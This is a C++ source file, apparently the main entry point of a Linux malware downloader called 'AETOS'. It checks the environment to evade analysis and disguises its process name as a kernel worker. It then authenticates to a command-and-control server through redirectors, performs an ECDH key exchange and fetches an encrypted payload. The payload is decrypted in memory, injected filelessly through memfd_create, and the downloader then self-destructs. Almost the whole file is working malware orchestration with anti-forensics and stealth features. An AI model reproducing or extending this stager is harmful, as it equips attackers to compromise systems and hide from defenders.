/*
 * AETOS Downloader — Main Entry Point
 * ─────────────────────────────────────
 * Orchestrates the complete download-decrypt-inject pipeline:
 *
 *   1. Evasion checks (environment must be clean)
 *   2. Generate agent identity
 *   3. Connect to a working redirector
 *   4. Register with C2 via HMAC challenge-response
 *   5. Perform ECDH key exchange
 *   6. Request and receive encrypted payload
 *   7. Decrypt payload in memory (AES-256-GCM)
 *   8. Inject payload via memfd_create (fileless)
 *   9. Destroy all keys and self-destruct
 *
 * Compilation:
 *   See CMakeLists.txt and build.sh
 */

#include "comms.h"
#include "config.h"
#include "crypto.h"
#include "evasion.h"
#include "injector.h"


#include <chrono>
#include <cstring>
#include <iostream>
#include <random>
#include <sstream>
#include <string>
#include <thread>
#include <vector>


// Simple JSON serialization helpers (no external dependency needed)
namespace json {

std::string encode_string(const std::string &key, const std::string &value) {
  return "\"" + key + "\":\"" + value + "\"";
}

std::string encode_bytes(const std::string &key,
                         const std::vector<uint8_t> &data) {
  return "\"" + key + "\":\"" + aetos::crypto::to_hex(data) + "\"";
}

std::string wrap_object(const std::vector<std::string> &fields) {
  std::string result = "{";
  for (size_t i = 0; i < fields.size(); i++) {
    result += fields[i];
    if (i + 1 < fields.size())
      result += ",";
  }
  result += "}";
  return result;
}

// Extract a string value from a simple JSON object (no nested objects)
std::string extract_string(const std::string &json_str,
                           const std::string &key) {
  std::string search = "\"" + key + "\":\"";
  size_t pos = json_str.find(search);
  if (pos == std::string::npos)
    return "";
  pos += search.length();
  size_t end = json_str.find("\"", pos);
  if (end == std::string::npos)
    return "";
  return json_str.substr(pos, end - pos);
}

} // namespace json

// ─── Protocol Flow
// ─────────────────────────────────────────────────────────────

namespace {

using namespace aetos;

// Step 1: Register agent with C2 and complete HMAC challenge-response auth
bool register_agent(comms::CommsManager &comm, const std::string &agent_id) {
  // Send registration request with agent ID and campaign
  std::string reg_body = json::wrap_object({
      json::encode_string("agent_id", agent_id),
      json::encode_string("campaign", config::CAMPAIGN_ID),
      json::encode_string("os", "linux"),
      json::encode_string("arch", "x86_64"),
  });

  std::vector<uint8_t> body_bytes(reg_body.begin(), reg_body.end());
  auto resp =
      comm.post(config::ENDPOINT_REGISTER, body_bytes, "application/json");

  if (!resp.success)
    return false;

  // C2 responds with a challenge nonce
  std::string challenge = json::extract_string(resp.body, "challenge");
  if (challenge.empty())
    return false;

  // Compute HMAC-SHA256(challenge, PSK) as proof of knowledge
  auto challenge_bytes = crypto::from_hex(challenge);
  auto psk = std::string(config::AGENT_PSK);
  auto hmac = crypto::hmac_sha256(challenge_bytes,
                                  std::vector<uint8_t>(psk.begin(), psk.end()));

  // Send HMAC response
  std::string auth_body = json::wrap_object({
      json::encode_string("agent_id", agent_id),
      json::encode_bytes("response", hmac),
  });

  std::vector<uint8_t> auth_bytes(auth_body.begin(), auth_body.end());
  auto auth_resp =
      comm.post(config::ENDPOINT_REGISTER, auth_bytes, "application/json");

  if (!auth_resp.success)
    return false;

  // Check for successful authentication
  std::string status = json::extract_string(auth_resp.body, "status");
  return (status == "authenticated");
}

// Step 2: Perform ECDH key exchange and derive session keys
crypto::SessionKeys perform_key_exchange(comms::CommsManager &comm,
                                         const std::string &agent_id) {
  crypto::SessionKeys session;

  // Generate our ECDH key pair
  auto our_keypair = crypto::generate_ecdh_keypair();
  if (!our_keypair.valid)
    return session;

  // Send our public key to C2
  std::string kex_body = json::wrap_object({
      json::encode_string("agent_id", agent_id),
      json::encode_bytes("public_key", our_keypair.public_key),
  });

  std::vector<uint8_t> kex_bytes(kex_body.begin(), kex_body.end());
  auto resp =
      comm.post(config::ENDPOINT_HANDSHAKE, kex_bytes, "application/json");

  if (!resp.success) {
    // Wipe our private key
    crypto::secure_wipe_vector(our_keypair.private_key);
    return session;
  }

  // Extract C2's public key from response
  std::string peer_pub_hex = json::extract_string(resp.body, "public_key");
  if (peer_pub_hex.empty()) {
    crypto::secure_wipe_vector(our_keypair.private_key);
    return session;
  }

  auto peer_public_key = crypto::from_hex(peer_pub_hex);

  // Compute shared secret
  auto shared_secret =
      crypto::compute_shared_secret(our_keypair, peer_public_key);

  // Immediately wipe our private key — it's no longer needed
  crypto::secure_wipe_vector(our_keypair.private_key);

  if (shared_secret.empty())
    return session;

  // Derive session keys via HKDF
  session = crypto::derive_session_keys(shared_secret, agent_id);

  // Wipe the shared secret
  crypto::secure_wipe_vector(shared_secret);

  return session;
}

// Step 3: Request, receive, and decrypt the payload
std::vector<uint8_t> retrieve_payload(comms::CommsManager &comm,
                                      const std::string &agent_id,
                                      const crypto::SessionKeys &session) {
  std::vector<uint8_t> payload;

  // Request payload from C2
  std::string req_body = json::wrap_object({
      json::encode_string("agent_id", agent_id),
      json::encode_string("action", "request_payload"),
  });

  // HMAC the request body for integrity
  auto req_hmac = crypto::hmac_sha256(
      std::vector<uint8_t>(req_body.begin(), req_body.end()), session.mac_key);

  // Append HMAC to request
  std::string authed_body = json::wrap_object({
      json::encode_string("agent_id", agent_id),
      json::encode_string("action", "request_payload"),
      json::encode_bytes("mac", req_hmac),
  });

  std::vector<uint8_t> req_bytes(authed_body.begin(), authed_body.end());
  auto resp =
      comm.post(config::ENDPOINT_PAYLOAD, req_bytes, "application/json");

  if (!resp.success || resp.body.empty())
    return payload;

  // The response body is the encrypted payload (raw binary, not JSON)
  // Format: [12-byte IV][ciphertext][16-byte TAG]
  std::vector<uint8_t> encrypted(resp.body.begin(), resp.body.end());

  // Decrypt with session encryption key
  payload = crypto::aes_gcm_decrypt(encrypted, session.encryption_key);

  // Wipe the encrypted data from memory
  crypto::secure_wipe_vector(encrypted);

  return payload;
}

// Add randomized initial delay to avoid synchronized beaconing
void initial_jitter() {
  auto seed =
      std::chrono::high_resolution_clock::now().time_since_epoch().count();
  std::mt19937 rng(static_cast<unsigned int>(seed ^ getpid()));
  std::uniform_int_distribution<int> dist(2000, 15000); // 2-15 seconds
  std::this_thread::sleep_for(std::chrono::milliseconds(dist(rng)));
}

} // anonymous namespace

// ─── Main
// ──────────────────────────────────────────────────────────────────────

int main(int argc, char *argv[]) {
  using namespace aetos;

  // ── Phase 0: Anti-forensics setup ──
  // Scrub our argv immediately so we don't show up as suspicious in /proc
  injector::scrub_argv(argc, argv, "[kworker/u8:2-events_unbound]");

  // Randomized initial delay to avoid detection via synchronized execution
  initial_jitter();

  // ── Phase 1: Environmental checks ──
  // All evasion checks must pass before any network activity
  if (!evasion::environment_is_clean()) {
    // Environment is hostile — abort silently
    // No self-destruct here to avoid leaving forensic indicators
    return 0;
  }

  // ── Phase 2: Initialize communications ──
  comms::CommsManager comm;
  if (!comm.initialize()) {
    return 0;
  }

  // Generate hardware-fingerprinted agent ID
  std::string agent_id = comms::generate_agent_id();

  // ── Phase 3: Connect to infrastructure ──
  int total_failures = 0;

  if (!comm.connect_to_redirector()) {
    // Could not reach any redirector
    total_failures++;

    if (total_failures >= config::DEAD_MAN_MAX_TOTAL_FAILURES) {
      // Dead man's switch — self-destruct
      comm.shutdown();
      injector::self_destruct();
    }
    return 0;
  }

  // ── Phase 4: Authenticate with C2 ──
  bool authenticated = false;
  for (int attempt = 0; attempt < 3; attempt++) {
    if (register_agent(comm, agent_id)) {
      authenticated = true;
      break;
    }
    // Rotate redirector and retry
    comm.rotate_redirector();
    std::this_thread::sleep_for(
        std::chrono::seconds(static_cast<int>(config::RETRY_DELAY_BASE)));
  }

  if (!authenticated) {
    comm.shutdown();
    return 0;
  }

  // ── Phase 5: Key Exchange ──
  auto session = perform_key_exchange(comm, agent_id);
  if (!session.valid) {
    comm.shutdown();
    return 0;
  }

  // ── Phase 6: Retrieve and Decrypt Payload ──
  auto payload = retrieve_payload(comm, agent_id, session);

  // ── Phase 7: Destroy Session Keys IMMEDIATELY ──
  // Critical: keys must not persist in memory during payload execution
  session.destroy();

  if (payload.empty()) {
    comm.shutdown();
    return 0;
  }

  // ── Phase 8: Inject Payload (Fileless) ──
  auto injection = injector::inject_auto(payload, "");

  // ── Phase 9: Wipe payload from our process memory ──
  crypto::secure_wipe_vector(payload);

  // ── Phase 10: Shutdown and Self-Destruct ──
  comm.shutdown();

  if (injection.success) {
    // Payload is running in a separate process
    // Self-destruct to remove all traces of the downloader
    injector::self_destruct();
  }

  return 0;
}
